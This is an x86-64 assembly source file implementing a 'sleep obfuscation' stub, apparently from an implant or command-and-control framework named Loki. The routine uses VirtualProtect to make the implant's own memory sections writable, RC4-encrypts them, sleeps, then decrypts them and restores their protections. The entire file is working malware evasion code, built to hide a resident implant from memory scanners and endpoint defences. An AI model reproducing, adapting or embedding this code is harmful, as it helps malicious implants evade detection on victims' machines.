.intel_syntax noprefix
.text
.globl loki_sleep_stub_start
.globl loki_sleep_stub_end
.p2align 4
/* Context layout (loki_sleep_context):
 *   0   VirtualProtect
 *   8   Sleep
 *   16  sleep_ms
 *   20  section_count
 *   24  old_protect
 *   28  completed
 *   32  sections[16] { base, size, protect, reserved }
 *   416 key[32]
 * Stack layout:
 *   [rsp + 0x00] shadow space for Windows API calls
 *   [rsp + 0x20] RC4 S-box (256 bytes), i (256), j (257)
 */
loki_sleep_stub_start:
    push rbx
    push rsi
    push rdi
    push r12
    push r13
    push r14
    push r15
    sub rsp, 0x140
    mov rbx, rcx
    lea r14, [rsp + 0x20]

    /* RC4 key schedule with the 32-byte per-sleep key. */
    xor eax, eax
.Linit_s:
    mov byte ptr [r14 + rax], al
    inc eax
    cmp eax, 256
    jne .Linit_s
    mov byte ptr [r14 + 256], 0
    mov byte ptr [r14 + 257], 0
    xor r8d, r8d
    xor r9d, r9d
    lea rsi, [rbx + 416]
.Lksa:
    movzx eax, byte ptr [r14 + r8]
    add r9d, eax
    mov eax, r8d
    and eax, 31
    movzx ecx, byte ptr [rsi + rax]
    add r9d, ecx
    and r9d, 255
    mov al, byte ptr [r14 + r8]
    mov r11b, byte ptr [r14 + r9]
    mov byte ptr [r14 + r8], r11b
    mov byte ptr [r14 + r9], al
    inc r8d
    cmp r8d, 256
    jne .Lksa

    /* RC4-drop768: discard 768 keystream bytes before the image. */
    mov r10d, 768
.Ldrop:
    movzx r8d, byte ptr [r14 + 256]
    inc r8d
    and r8d, 255
    mov byte ptr [r14 + 256], r8b
    movzx eax, byte ptr [r14 + r8]
    movzx r9d, byte ptr [r14 + 257]
    add r9d, eax
    and r9d, 255
    mov byte ptr [r14 + 257], r9b
    mov al, byte ptr [r14 + r8]
    mov r11b, byte ptr [r14 + r9]
    mov byte ptr [r14 + r8], r11b
    mov byte ptr [r14 + r9], al
    movzx eax, byte ptr [r14 + r8]
    movzx edx, byte ptr [r14 + r9]
    add eax, edx
    and eax, 255
    mov dl, byte ptr [r14 + rax]
    dec r10d
    jne .Ldrop

    mov r12d, dword ptr [rbx + 20]
    lea r13, [rbx + 32]
.Lencrypt_loop:
    test r12d, r12d
    je .Lsleep
    mov rcx, qword ptr [r13 + 0]
    mov rdx, qword ptr [r13 + 8]
    mov r8d, 4
    lea r9, [rbx + 24]
    mov rax, qword ptr [rbx + 0]
    call rax

    mov rsi, qword ptr [r13 + 0]
    mov rcx, qword ptr [r13 + 8]
.Lencrypt_byte:
    test rcx, rcx
    je .Lnext1
    movzx r8d, byte ptr [r14 + 256]
    inc r8d
    and r8d, 255
    mov byte ptr [r14 + 256], r8b
    movzx eax, byte ptr [r14 + r8]
    movzx r9d, byte ptr [r14 + 257]
    add r9d, eax
    and r9d, 255
    mov byte ptr [r14 + 257], r9b
    mov al, byte ptr [r14 + r8]
    mov r11b, byte ptr [r14 + r9]
    mov byte ptr [r14 + r8], r11b
    mov byte ptr [r14 + r9], al
    movzx eax, byte ptr [r14 + r8]
    movzx edx, byte ptr [r14 + r9]
    add eax, edx
    and eax, 255
    mov dl, byte ptr [r14 + rax]
    xor byte ptr [rsi], dl
    inc rsi
    dec rcx
    jmp .Lencrypt_byte
.Lnext1:
    add r13, 24
    dec r12d
    jmp .Lencrypt_loop

.Lsleep:
    mov ecx, dword ptr [rbx + 16]
    mov rax, qword ptr [rbx + 8]
    call rax

    /* Reinitialize RC4 so decryption consumes the same stream from byte 0. */
    xor eax, eax
.Linit_s2:
    mov byte ptr [r14 + rax], al
    inc eax
    cmp eax, 256
    jne .Linit_s2
    mov byte ptr [r14 + 256], 0
    mov byte ptr [r14 + 257], 0
    xor r8d, r8d
    xor r9d, r9d
    lea rsi, [rbx + 416]
.Lksa2:
    movzx eax, byte ptr [r14 + r8]
    add r9d, eax
    mov eax, r8d
    and eax, 31
    movzx ecx, byte ptr [rsi + rax]
    add r9d, ecx
    and r9d, 255
    mov al, byte ptr [r14 + r8]
    mov r11b, byte ptr [r14 + r9]
    mov byte ptr [r14 + r8], r11b
    mov byte ptr [r14 + r9], al
    inc r8d
    cmp r8d, 256
    jne .Lksa2

    mov r10d, 768
.Ldrop2:
    movzx r8d, byte ptr [r14 + 256]
    inc r8d
    and r8d, 255
    mov byte ptr [r14 + 256], r8b
    movzx eax, byte ptr [r14 + r8]
    movzx r9d, byte ptr [r14 + 257]
    add r9d, eax
    and r9d, 255
    mov byte ptr [r14 + 257], r9b
    mov al, byte ptr [r14 + r8]
    mov r11b, byte ptr [r14 + r9]
    mov byte ptr [r14 + r8], r11b
    mov byte ptr [r14 + r9], al
    movzx eax, byte ptr [r14 + r8]
    movzx edx, byte ptr [r14 + r9]
    add eax, edx
    and eax, 255
    mov dl, byte ptr [r14 + rax]
    dec r10d
    jne .Ldrop2

    mov r12d, dword ptr [rbx + 20]
    lea r13, [rbx + 32]
.Ldecrypt_loop:
    test r12d, r12d
    je .Ldone
    mov rsi, qword ptr [r13 + 0]
    mov rcx, qword ptr [r13 + 8]
.Ldecrypt_byte:
    test rcx, rcx
    je .Lrestore
    movzx r8d, byte ptr [r14 + 256]
    inc r8d
    and r8d, 255
    mov byte ptr [r14 + 256], r8b
    movzx eax, byte ptr [r14 + r8]
    movzx r9d, byte ptr [r14 + 257]
    add r9d, eax
    and r9d, 255
    mov byte ptr [r14 + 257], r9b
    mov al, byte ptr [r14 + r8]
    mov r11b, byte ptr [r14 + r9]
    mov byte ptr [r14 + r8], r11b
    mov byte ptr [r14 + r9], al
    movzx eax, byte ptr [r14 + r8]
    movzx edx, byte ptr [r14 + r9]
    add eax, edx
    and eax, 255
    mov dl, byte ptr [r14 + rax]
    xor byte ptr [rsi], dl
    inc rsi
    dec rcx
    jmp .Ldecrypt_byte
.Lrestore:
    mov rcx, qword ptr [r13 + 0]
    mov rdx, qword ptr [r13 + 8]
    mov r8d, dword ptr [r13 + 16]
    lea r9, [rbx + 24]
    mov rax, qword ptr [rbx + 0]
    call rax
    add r13, 24
    dec r12d
    jmp .Ldecrypt_loop
.Ldone:
    mov dword ptr [rbx + 28], 1
    add rsp, 0x140
    pop r15
    pop r14
    pop r13
    pop r12
    pop rdi
    pop rsi
    pop rbx
    ret
loki_sleep_stub_end:
